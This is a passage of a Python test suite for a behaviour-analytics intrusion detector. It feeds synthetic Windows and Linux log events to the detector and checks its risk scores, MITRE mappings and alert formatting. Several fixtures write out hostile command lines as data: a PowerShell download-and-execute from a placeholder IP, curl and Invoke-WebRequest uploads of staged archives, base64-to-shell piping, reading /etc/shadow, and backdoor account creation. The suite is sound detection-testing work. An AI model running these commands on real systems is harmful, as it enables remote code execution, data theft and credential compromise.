        _win_rec("4624", {"targetUserName": "user_02", "logonType": "3", "ipAddress": "-"}, channel="Security", rule_id="60106", agent_id="WIN-NEW-03", second=1),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-03\\user_02",
                "parentImage": "C:\\Program Files\\Python313\\python.exe",
                "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "commandLine": '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --headless --disable-gpu --dump-dom http://127.0.0.1:8085/portal',
            },
            agent_id="WIN-NEW-03",
            rule_id="67027",
            second=4,
        ),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-03\\user_02",
                "parentImage": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "commandLine": '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --type=crashpad-handler --user-stream-region=4720,65568',
            },
            agent_id="WIN-NEW-03",
            rule_id="67027",
            second=5,
        ),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-03\\user_02",
                "parentImage": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "commandLine": '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --type=utility --field-trial-handle=2148,i,8633479875380617443,12286408472065170767,262144',
            },
            agent_id="WIN-NEW-03",
            rule_id="67027",
            second=6,
        ),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-03\\user_02",
                "parentImage": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "commandLine": '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --type=renderer --pseudonymization-salt-handle=2252,i,5625473279973088456,4118469800190784649,4',
            },
            agent_id="WIN-NEW-03",
            rule_id="67027",
            second=7,
        ),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-03\\user_02",
                "parentImage": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                "commandLine": '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --type=gpu-process --gpu-preferences=4799',
            },
            agent_id="WIN-NEW-03",
            rule_id="67027",
            second=8,
        ),
    ]
    res13 = _evaluate_collector_records(
        engine,
        fp13_events,
        agent_id="WIN-NEW-03",
        user_id="user_02",
        pre_known_processes=["msedge.exe"],
    )
    cmds13_str = "\n".join(res13.get("forensic", {}).get("sample_command_lines", [])).lower()
    helper_filtered_13 = (
        "--dump-dom" in cmds13_str
        and "--type=utility" not in cmds13_str
        and "--type=crashpad-handler" not in cmds13_str
        and "--type=renderer" not in cmds13_str
        and "--type=gpu-process" not in cmds13_str
        and "msedge.exe" in res13.get("known_processes_after", [])
    )
    cases.append((
        "FP-13",
        "Collector filter subproses helper Edge (--type=*) tetap pertahankan induk & known_processes",
        res13,
        helper_filtered_13 and res13["severity"] == "NORMAL" and res13["score"] < 65.0 and not res13["mitre_ids"] and not res13["is_quarantined"],
    ))

    return [{"id": cid, "desc": desc, "res": r, "pass": ok} for cid, desc, r, ok in cases]


def run_suite_b(engine: UEBAInferenceEngine) -> List[Dict[str, Any]]:
    cases = []

    # TP-01: 3x gagal logon (EID 4625) -> T1110
    tp01_events = [
        _win_rec("4625", {"targetUserName": "user_01", "ipAddress": "198.51.100.77"}, channel="Security", rule_id="60122", second=i)
        for i in (1, 5, 9)
    ]
    res01 = _evaluate_collector_records(engine, tp01_events, user_id="user_01")
    cases.append(("TP-01", "3x Gagal Logon EID 4625 (T1110)", res01, res01["score"] >= 78.5 and res01["severity"] in {"WARNING", "CRITICAL"} and res01["is_quarantined"] and "T1110" in res01["mitre_ids"]))

    # TP-02: EID 4663 Object Access Denied C:\UEBA-Lab\Restricted\Gaji.xlsx -> T1083
    tp02_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("4663", {"subjectUserName": "user_01", "objectName": "C:\\UEBA-Lab\\Restricted\\Gaji.xlsx"}, channel="Security", rule_id="60109", keywords="0x8010000000000000", second=8),
    ]
    res02 = _evaluate_collector_records(engine, tp02_events, user_id="user_01")
    cases.append(("TP-02", "EID 4663 Restricted\\Gaji.xlsx Denied (T1083)", res02, res02["score"] >= 78.5 and res02["severity"] in {"WARNING", "CRITICAL"} and res02["is_quarantined"] and "T1083" in res02["mitre_ids"]))

    # TP-03: Phishing Macro excel.exe -> powershell.exe -> T1566.001
    tp03_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "commandLine": "powershell.exe -NoP -W Hidden -c whoami"}, second=8),
    ]
    res03 = _evaluate_collector_records(engine, tp03_events, user_id="user_01")
    cases.append(("TP-03", "Makro Phishing excel.exe -> powershell.exe (T1566.001)", res03, res03["score"] >= 78.5 and res03["severity"] in {"WARNING", "CRITICAL"} and res03["is_quarantined"] and "T1566.001" in res03["mitre_ids"]))

    # TP-04: powershell.exe -enc <base64> + EID 4104 DownloadString/FromBase64String -> T1059.001
    tp04_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "commandLine": "powershell.exe -enc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBzACAANQA="}, rule_id="92032", second=5),
        _win_rec("4104", {"scriptBlockText": "$b=[System.Convert]::FromBase64String('UwB0AGEAcgB0'); IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.42/s.ps1')", "path": ""}, channel="Microsoft-Windows-PowerShell/Operational", rule_id="92104", second=6),
    ]
    res04 = _evaluate_collector_records(engine, tp04_events, user_id="user_01")
    cases.append(("TP-04", "PowerShell -enc + EID 4104 DownloadString/FromBase64 (T1059.001)", res04, res04["score"] >= 78.5 and res04["severity"] in {"WARNING", "CRITICAL"} and res04["is_quarantined"] and "T1059.001" in res04["mitre_ids"]))

    # TP-05: CLI exfil (curl.exe/powershell EID 3) + staging tar.exe -cf C:\Temp\stage.zip -> T1560
    tp05_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\tar.exe", "commandLine": "tar.exe -cf C:\\Temp\\stage.zip C:\\Users\\user_01\\Documents"}, second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\curl.exe", "commandLine": "curl.exe -X POST --data-binary @C:\\Temp\\stage.zip http://198.51.100.42:8080/upload"}, second=8),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Windows\\System32\\curl.exe", "destinationIp": "198.51.100.42"}, second=9),
    ]
    res05 = _evaluate_collector_records(engine, tp05_events, user_id="user_01")
    cases.append(("TP-05", "Staging tar.exe -cf C:\\Temp\\stage.zip + curl.exe EID 3 (T1560)", res05, res05["score"] >= 78.5 and res05["severity"] in {"WARNING", "CRITICAL"} and res05["is_quarantined"] and "T1560" in res05["mitre_ids"]))

    # TP-06: USB storage USBSTOR + staging archive ke \Temp\ -> T1052.001
    tp06_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("6416", {"deviceId": "USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra\\4C5300010508", "deviceDescription": "SanDisk Ultra USB Device", "className": "DiskDrive"}, channel="Security", rule_id="60190", second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\tar.exe", "commandLine": "tar.exe -cf C:\\Users\\Public\\usb_stage.zip C:\\Users\\user_01\\Documents"}, second=10),
    ]
    res06 = _evaluate_collector_records(engine, tp06_events, user_id="user_01")
    cases.append(("TP-06", "USBSTOR EID 6416 + Staging Archive \\Users\\Public\\ (T1052.001)", res06, res06["score"] >= 78.5 and res06["severity"] in {"WARNING", "CRITICAL"} and res06["is_quarantined"] and "T1052.001" in res06["mitre_ids"]))

    # TP-07: reg.exe add CurrentVersion\Run (EID 13) -> T1547.001
    tp07_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\reg.exe", "commandLine": 'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d "C:\\Users\\Public\\svc.exe" /f'}, second=5),
        _win_rec("13", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Windows\\System32\\reg.exe", "targetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"}, second=6),
    ]
    res07 = _evaluate_collector_records(engine, tp07_events, user_id="user_01")
    cases.append(("TP-07", "reg.exe add CurrentVersion\\Run EID 13 (T1547.001)", res07, res07["score"] >= 78.5 and res07["severity"] in {"WARNING", "CRITICAL"} and res07["is_quarantined"] and "T1547.001" in res07["mitre_ids"]))

    # TP-08: Linux 18F rantai pengintaian & eskalasi (whoami + sudo -l + cat /etc/passwd + find / -perm -4000 + ss -tulpn) -> Multi-Tactic
    tp08_events = [
        _linux_exec_rec("whoami", "/usr/bin/whoami", auid="1001", second=2),
        _linux_exec_rec("sudo -l", "/usr/bin/sudo", auid="1001", second=5),
        _linux_exec_rec("cat /etc/passwd", "/usr/bin/cat", auid="1001", second=8),
        _linux_exec_rec("find / -perm -4000", "/usr/bin/find", auid="1001", second=11),
        _linux_exec_rec("ss -tulpn", "/usr/bin/ss", auid="1001", second=14),
    ]
    res08 = _evaluate_collector_records(engine, tp08_events, os_type="linux", agent_id="LIN-AZURE-01", user_id="lin_user01")
    cases.append((
        "TP-08",
        "Linux 18F Rantai Recon + Eskalasi Multi-Taktik (whoami + sudo -l + /etc/passwd + SUID)",
        res08,
        res08["score"] >= 85.0
        and res08["severity"] in {"WARNING", "CRITICAL"}
        and res08["is_quarantined"]
        and "T1087.001" in res08["mitre_ids"]
        and "T1548.003" in res08["mitre_ids"]
        and "T1083" in res08["mitre_ids"],
    ))

    # TP-09: Windows 18F whoami /all + net localgroup administrators (Discovery + Persistence Multi-Tactic)
    tp09_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\whoami.exe", "commandLine": "whoami.exe /all"}, second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\net.exe", "commandLine": "net.exe localgroup administrators"}, second=9),
    ]
    res09 = _evaluate_collector_records(engine, tp09_events, user_id="user_01")
    cases.append((
        "TP-09",
        "Windows 18F whoami /all + net localgroup administrators (Multi-Tactic)",
        res09,
        res09["score"] >= 85.0
        and res09["severity"] in {"WARNING", "CRITICAL"}
        and res09["is_quarantined"]
        and "T1087" in res09["mitre_ids"]
        and "T1098" in res09["mitre_ids"],
    ))

    # TP-10: Konteks EID eksplisit (EID 4798, EID 4720, EID 4732) & net user /add tetap terdeteksi 100%
    tp10_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("4720", {"targetUserName": "svc_backdoor", "subjectUserName": "user_01"}, channel="Security", rule_id="60110", second=4),
        _win_rec("4732", {"targetUserName": "Administrators", "subjectUserName": "user_01"}, channel="Security", rule_id="60111", second=6),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\net.exe", "commandLine": "net.exe user svc_backdoor P@ssw0rd! /add"}, second=8),
    ]
    res10 = _evaluate_collector_records(engine, tp10_events, user_id="user_01")
    eid4798_ctx = [m["technique_id"] for m in map_forensic_to_mitre({"sample_command_lines": ["EID 4798 A user's local group membership was enumerated"], "triggered_wazuh_rules": []}, {}, os_type="windows")]
    eid4798_rule = [m["technique_id"] for m in map_forensic_to_mitre({"sample_command_lines": ["msedge.exe"], "triggered_wazuh_rules": ["4798"]}, {}, os_type="windows")]
    cases.append((
        "TP-10",
        "EID 4720/4732/4798 eksplisit & net user /add (T1098 + T1087)",
        res10,
        res10["score"] >= 78.5
        and res10["severity"] in {"WARNING", "CRITICAL"}
        and res10["is_quarantined"]
        and "T1098" in res10["mitre_ids"]
        and "T1087" in eid4798_ctx
        and "T1087" in eid4798_rule,
    ))

    return [{"id": cid, "desc": desc, "res": r, "pass": ok} for cid, desc, r, ok in cases]


def run_suite_c(engine: UEBAInferenceEngine) -> List[Dict[str, Any]]:
    cases = []

    v25_presets: Dict[str, Dict[str, Any]] = {
        "v25_normal": {
            "desc": "Windows v2.5 (16F) Normal Staff (user_02)",
            "profile": "General_Staff",
            "expect_attack": False,
            "cmdline": [r'winword.exe "C:\Users\user_02\Documents\Proposal_Klien.docx" | msedge.exe https://portal.corp.local'],
            "rules": ["60118", "92004"],
            "features": {
                "total_events": 11, "logon_count": 4, "privileged_logon_count": 0, "failed_count": 0,
                "off_hours_events": 0, "is_weekend": 0, "avg_hour": 14.0, "unique_targets": 4,
                "unique_processes": 6, "process_diversity": 0.5455, "admin_action_count": 1,
                "doc_action_count": 2, "calc_count": 0, "creative_count": 0, "admin_ratio": 0.0909, "doc_ratio": 0.1818,
            },
        },
        "v25_benign_drift": {
            "desc": "Windows v2.5 (16F) Benign Drift (user_03)",
            "profile": "Privileged_Staff",
            "expect_attack": False,
            "cmdline": [r'calc.exe | mspaint.exe "C:\Users\user_03\Pictures\topologi_jaringan.png" | tasklist.exe /svc'],
            "rules": ["60107", "92004"],
            "features": {
                "total_events": 18, "logon_count": 2, "privileged_logon_count": 2, "failed_count": 0,
                "off_hours_events": 0, "is_weekend": 0, "avg_hour": 14.0, "unique_targets": 4,
                "unique_processes": 5, "process_diversity": 0.2778, "admin_action_count": 2,
                "doc_action_count": 2, "calc_count": 5, "creative_count": 5, "admin_ratio": 0.1111, "doc_ratio": 0.1111,
            },
        },
        "v25_scen_a": {
            "desc": "Windows v2.5 (16F) Skenario A Privilege/Recon",
            "profile": "General_Staff",
            "expect_attack": True,
            "cmdline": [r'cmd.exe /c whoami /all & net localgroup administrators | powershell.exe -NoP -Command "Get-Acl C:\Shares\Restricted | Format-List"'],
            "rules": ["67027", "92036"],
            "features": {
                "total_events": 21, "logon_count": 2, "privileged_logon_count": 1, "failed_count": 0,
                "off_hours_events": 21, "is_weekend": 0, "avg_hour": 22.15, "unique_targets": 4,
                "unique_processes": 8, "process_diversity": 0.381, "admin_action_count": 6,
                "doc_action_count": 0, "calc_count": 0, "creative_count": 0, "admin_ratio": 0.2857, "doc_ratio": 0.0,
            },
        },
        "v25_scen_b": {
            "desc": "Windows v2.5 (16F) Skenario B Data Staging",
            "profile": "General_Staff",
            "expect_attack": True,
            "cmdline": [r"Audit Object Access Denied (EID 4663) on C:\Restricted\Gaji_2026.xlsx | tar.exe -a -cf C:\Temp\staging_docs.zip C:\Users\user_02\Documents\*.pdf"],
            "rules": ["60109", "92039"],
            "features": {
                "total_events": 26, "logon_count": 2, "privileged_logon_count": 1, "failed_count": 3,
                "off_hours_events": 26, "is_weekend": 1, "avg_hour": 14.5, "unique_targets": 5,
                "unique_processes": 7, "process_diversity": 0.2692, "admin_action_count": 4,
                "doc_action_count": 8, "calc_count": 0, "creative_count": 0, "admin_ratio": 0.1538, "doc_ratio": 0.3077,
            },
        },
        "v25_scen_c": {
            "desc": "Windows v2.5 (16F) Skenario C Brute Force + -enc",
            "profile": "General_Staff",
            "expect_attack": True,
            "cmdline": [r"Failed Logon 4625 (x15) -> net.exe use \\WIN-SIM-VM01\IPC$ | powershell.exe -enc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBzACAANQA="],
            "rules": ["60122", "92032"],
            "features": {
                "total_events": 34, "logon_count": 2, "privileged_logon_count": 1, "failed_count": 15,
                "off_hours_events": 34, "is_weekend": 0, "avg_hour": 2.3, "unique_targets": 6,
                "unique_processes": 9, "process_diversity": 0.2647, "admin_action_count": 7,
                "doc_action_count": 1, "calc_count": 0, "creative_count": 0, "admin_ratio": 0.2059, "doc_ratio": 0.0294,
            },
        },
        "v25_scen_d": {
            "desc": "Windows v2.5 (16F) Skenario D Zero-Day C2 Exfil",
            "profile": "General_Staff",
            "expect_attack": True,
            "cmdline": [r"schtasks.exe /query /fo LIST /v | certutil.exe -encode C:\Temp\rekap.csv C:\Temp\rekap.b64 | powershell.exe Invoke-WebRequest -Uri http://198.51.100.42:8080/upload -Method POST"],
            "rules": ["92036", "92041"],
            "features": {
                "total_events": 29, "logon_count": 2, "privileged_logon_count": 1, "failed_count": 0,
                "off_hours_events": 29, "is_weekend": 0, "avg_hour": 23.4, "unique_targets": 5,
                "unique_processes": 10, "process_diversity": 0.3448, "admin_action_count": 9,
                "doc_action_count": 3, "calc_count": 0, "creative_count": 0, "admin_ratio": 0.3103, "doc_ratio": 0.1034,
            },
        },
    }

    for cid, spec in v25_presets.items():
        feats = WindowsFeaturesInput(**spec["features"]).model_dump()
        fe = {"sample_command_lines": spec["cmdline"], "triggered_wazuh_rules": spec["rules"]}
        prelim_m = map_forensic_to_mitre(fe, feats, "", os_type="windows")
        pred = engine.evaluate_single(feats, spec["profile"], has_mitre_threat=bool(prelim_m), os_type="windows")
        score = float(pred["hybrid_ensemble"]["combined_risk_score"])
        sev = pred["hybrid_ensemble"]["severity"]
        xgb = float(pred["xgboost"]["risk_score"])
        mitre = map_forensic_to_mitre(fe, feats, sev, os_type="windows")
        quarantined, _ = evaluate_sanitization_gate(score, xgb, sev, mitre, fe, features_dict=feats)
        if spec["expect_attack"]:
            ok = score >= 78.5 and sev in {"WARNING", "CRITICAL"} and bool(mitre)
        else:
            ok = score < 65.0 and sev == "NORMAL" and not mitre and not quarantined
        cases.append((cid, spec["desc"], {"score": score, "severity": sev, "mitre_ids": [m["technique_id"] for m in mitre], "is_quarantined": quarantined}, ok))

    # Linux 18F Normal vs Attacks
    lin_normal_events = [
        _linux_exec_rec("tar -czf /home/lin_user01/backup.tar.gz /home/lin_user01/docs", "/usr/bin/tar", second=5),
        _linux_exec_rec("curl -I https://intranet.corp.local", "/usr/bin/curl", second=10),
    ]
    res_lin_norm = _evaluate_collector_records(engine, lin_normal_events, os_type="linux", agent_id="LIN-AZURE-01", user_id="lin_user01")
    cases.append((
        "linux_normal",
        "Linux 18F Normal (tar $HOME backup + curl -I)",
        res_lin_norm,
        res_lin_norm["severity"] == "NORMAL" and res_lin_norm["score"] < 65.0 and not res_lin_norm["mitre_ids"] and not res_lin_norm["is_quarantined"],
    ))

    lin_atk_shadow = [
        _linux_exec_rec("cat /etc/shadow", "/usr/bin/cat", second=5),
    ]
    res_lin_shadow = _evaluate_collector_records(engine, lin_atk_shadow, os_type="linux", agent_id="LIN-AZURE-01", user_id="lin_user01")
    cases.append((
        "linux_shadow",
        "Linux 18F Serangan (/etc/shadow dump -> T1003.008)",
        res_lin_shadow,
        res_lin_shadow["score"] >= 78.5 and res_lin_shadow["severity"] in {"WARNING", "CRITICAL"} and res_lin_shadow["is_quarantined"] and "T1003.008" in res_lin_shadow["mitre_ids"],
    ))

    lin_atk_b64 = [
        _linux_exec_rec("bash -c echo_ZWNobyBoaQ==_pipe_base64 -d | sh", "/usr/bin/bash", second=5),
    ]
    lin_atk_b64[0]["full_log"] = 'type=EXECVE msg=audit(1797000000.100:102): key="ueba_exec" auid=1001 base64 -d | sh'
    lin_atk_b64[0]["data"]["audit"]["execve"] = {"a0": "base64", "a1": "-d", "a2": "|", "a3": "sh"}
    res_lin_b64 = _evaluate_collector_records(engine, lin_atk_b64, os_type="linux", agent_id="LIN-AZURE-01", user_id="lin_user01")
    cases.append((
        "linux_base64_sh",
        "Linux 18F Serangan (base64 -d | sh -> T1027)",
        res_lin_b64,
        res_lin_b64["score"] >= 78.5 and res_lin_b64["severity"] in {"WARNING", "CRITICAL"} and res_lin_b64["is_quarantined"] and "T1027" in res_lin_b64["mitre_ids"],
    ))

    return [{"id": cid, "desc": desc, "res": r, "pass": ok} for cid, desc, r, ok in cases]


def run_win_unauth_bucketing_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Verifikasi penggabungan EID 4625 akun tak dikenal ke __unauthenticated_win__ + playbook skip Disable-LocalUser."""
    checks: List[Tuple[str, bool, str]] = []

    # 1. Botnet dictionary spray (5 nama palsu masing-masing 1x dari 194.180.48.149) -> 1 bucket __unauthenticated_win__
    spray_events = [
        _win_rec(
            "4625",
            {"targetUserName": uname, "targetUserSid": "S-1-0-0", "subStatus": "0xc0000064", "ipAddress": "194.180.48.149"},
            channel="Security",
            rule_id="60122",
            agent_id="WIN-NEW-03",
            second=idx * 3 + 1,
        )
        for idx, uname in enumerate(["aaa", "account", "admin", "admin1", "admin2"])
    ]
    res_spray = _evaluate_collector_records(
        engine,
        spray_events,
        agent_id="WIN-NEW-03",
        user_id="__unauthenticated_win__",
    )
    with tempfile.TemporaryDirectory() as tmpdir_spray:
        col_spray = CrossOSCollector(state_path=Path(tmpdir_spray) / "collector_state.json")
        for rec in spray_events:
            col_spray.ingest_line(json.dumps(rec))
        spray_bucket_users = sorted({b.user_id for b in col_spray.open_buckets.values()})

    spray_cmds = " | ".join(res_spray.get("forensic", {}).get("sample_command_lines", []))
    pb = build_response_playbook(
        agent_id="WIN-NEW-03",
        user_id="__unauthenticated_win__",
        os_type="windows",
        severity_level=res_spray["severity"],
        mitre_techniques=[{"technique_id": mid} for mid in res_spray["mitre_ids"]],
        explainability_mad=[{"feature": "failed_logon_count", "robust_z_score": 30.0}],
        forensic_evidence=res_spray.get("forensic"),
    )
    pb_cmds = [
        c.get("command", "")
        for c in ((pb or {}).get("phases") or {}).get("containment_out_of_band", {}).get("commands", [])
    ]
    spray_ok = (
        not res_spray.get("filtered_completely")
        and spray_bucket_users == ["__unauthenticated_win__"]
        and res_spray["features"].get("failed_logon_count") == 5
        and res_spray["score"] >= 78.5
        and "T1110" in res_spray["mitre_ids"]
        and "(admin2)" in spray_cmds
        and not any("Disable-LocalUser" in c for c in pb_cmds)
        and any("194.180.48.149" in c for c in pb_cmds)
    )
    checks.append((
        "win_botnet_spray_collapse",
        spray_ok,
        f"failed={res_spray['features'].get('failed_logon_count')} score={res_spray['score']:.2f} mitre={res_spray['mitre_ids']} pb_cmds={len(pb_cmds)}",
    ))

    # 2. Akun nyata non-lab (budi) yang pernah logon 4624 -> 4625 wrong password tetap dilacak ke budi
    valid_events = [
        _win_rec(
            "4624",
            {"targetUserName": "budi", "targetUserSid": "S-1-5-21-1000-2000-3000-1009", "logonType": "10", "ipAddress": "100.64.0.5"},
            channel="Security",
            rule_id="60118",
            agent_id="WIN-NEW-03",
            second=1,
        ),
        _win_rec(
            "4625",
            {"targetUserName": "budi", "subStatus": "0xc000006a", "ipAddress": "100.64.0.5"},
            channel="Security",
            rule_id="60122",
            agent_id="WIN-NEW-03",
            second=10,
        ),
    ]
    res_valid = _evaluate_collector_records(engine, valid_events, agent_id="WIN-NEW-03", user_id="budi")
    valid_ok = (
        not res_valid.get("filtered_completely")
        and res_valid["features"].get("logon_count") == 1
        and res_valid["features"].get("failed_logon_count") == 1
    )
    checks.append((
        "win_known_user_4625_preserved",
        valid_ok,
        f"logon={res_valid['features'].get('logon_count')} failed={res_valid['features'].get('failed_logon_count')}",
    ))

    # 3. Verifikasi format HTML Telegram untuk Investigator Forensik (deterministik, legacy, & markdown AI) + Playbook
    pred_sample = {
        "hybrid_ensemble": {"combined_risk_score": 93.0, "severity": "CRITICAL", "detection_source": "COLD_START_GUARD"},
        "xgboost": {"risk_score": 93.0},
        "isolation_forest": {"risk_score": 93.0, "raw_score": 0.6325},
        "explainability_mad": [{"feature": "failed_logon_count", "observed_value": 12.0, "profile_median": 0.0, "robust_z_score": 120.0}],
    }
    mitre_sample = [{"technique_id": "T1110", "name": "Brute Force", "tactic": "Credential Access"}]
    fe_sample = {
        "triggered_wazuh_rules": ["60122", "60204"],
        "sample_command_lines": ["EID 4625 Failed Logon from 194.180.48.149"],
        "auth_context": {"source_ips": ["194.180.48.149"]},
    }
    pb_sample = build_response_playbook(
        os_type="windows",
        severity_level="CRITICAL",
        user_id="lenovo",
        agent_id="WIN-NEW-03",
        mitre_techniques=mitre_sample,
        explainability_mad=pred_sample["explainability_mad"],
        forensic_evidence=fe_sample,
    )
    err_tag = f"Analisis Deterministik ({_summarize_llm_error(RuntimeError('HTTP 403 unsupported_country_region_territory'))})"
    ai_det = _build_deterministic_fallback(
        agent_id="WIN-NEW-03",
        user_id="lenovo",
        profile_baseline="General_Staff",
        pred=pred_sample,
        mitre_techniques=mitre_sample,
        forensic=fe_sample,
        context={"entity_profile": {"baseline_status": "NEW", "clean_window_count": 0}, "recent_windows": [{"severity_level": "CRITICAL"}]},
        playbook=pb_sample,
        note_tag=err_tag,
    )
    ai_md = "- **Akar Masalah**: Brute force `194.180.48.149` via RDP\n- **Verifikasi Awal**: Jalankan `Get-WinEvent -MaxEvents 10`"
    msg_det = format_critical_alert_message(
        user_id="lenovo",
        profile_baseline="General_Staff",
        host="WIN-NEW-03",
        pred=pred_sample,
        forensic=fe_sample,
        mitre_techniques=mitre_sample,
        alert_id=361,
        playbook=pb_sample,
        ai_explanation=ai_det,
    )
    msg_md = format_critical_alert_message(
        user_id="lenovo",
        profile_baseline="General_Staff",
        host="WIN-NEW-03",
        pred=pred_sample,
        forensic=fe_sample,
        mitre_techniques=mitre_sample,
        alert_id=361,
        playbook=pb_sample,
        ai_explanation=ai_md,
    )
    xml_ok = True
    try:
        ET.fromstring(f"<tg>{msg_det}</tg>")
        ET.fromstring(f"<tg>{msg_md}</tg>")
    except Exception:
        xml_ok = False
    tg_ok = (
        xml_ok
        and len(msg_det) <= 3950
        and len(msg_md) <= 3950
        and "<pre>Disable-LocalUser -Name lenovo</pre>" in msg_det
        and "194.180.48.149" in msg_det
        and "Disable-LocalUser -Name lenovo | New-NetFirewallRule" not in msg_det
        and "unsupported_country_region_terri" not in msg_det
        and "<code>194.180.48.149</code>" in msg_md
        and "<b>Akar Masalah:</b>" in msg_md
    )
    checks.append(("telegram_alert_html_formatting", tg_ok, f"len_det={len(msg_det)} len_md={len(msg_md)} xml_ok={xml_ok}"))

    # 4. Verifikasi Revisi 2: 1 taktik Discovery ringan tunggal ditahan di NOTICE (65.0-78.4), tidak eskalasi CRITICAL/WARNING
    low_disc_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\cmd.exe", "commandLine": "cmd.exe /c quser"}, second=6),
    ]
    res_low_disc = _evaluate_collector_records(engine, low_disc_events, user_id="user_01")
    low_disc_ok = (
        65.0 <= res_low_disc["score"] < 78.5
        and res_low_disc["severity"] == "NOTICE"
        and res_low_disc["is_quarantined"]
        and "T1087" in res_low_disc["mitre_ids"]
    )
    checks.append(("low_severity_discovery_notice_cap", low_disc_ok, f"score={res_low_disc['score']:.2f} sev={res_low_disc['severity']} mitre={res_low_disc['mitre_ids']}"))

    # 5. Verifikasi filter dini noise EID 4625 self-logon probe browser headless (Program Files x86 msedge.exe)
    probe_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
    ] + [
        _win_rec(
            "4625",
            {
                "subjectUserName": "WIN-VPS-01\\user_01",
                "targetUserName": "user_01",
                "logonType": "2",
                "ipAddress": "-",
                "processName": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            },
            channel="Security",
            rule_id="60122",
            second=4 + idx * 2,
        )
        for idx in range(3)
    ]
    res_probe = _evaluate_collector_records(engine, probe_events, user_id="user_01")
    probe_cmds = " ".join((res_probe.get("forensic") or {}).get("sample_command_lines", []))
    probe_rules = list((res_probe.get("forensic") or {}).get("triggered_wazuh_rules", []))
    standalone_probe = _evaluate_collector_records(engine, probe_events[1:], user_id="user_01")

    # Kontrol negatif: 4625 nyata (LogonType != 2, target != subject, IP eksternal, atau path non-ProgramFiles) tidak tersaring
    real_4625_variants = [
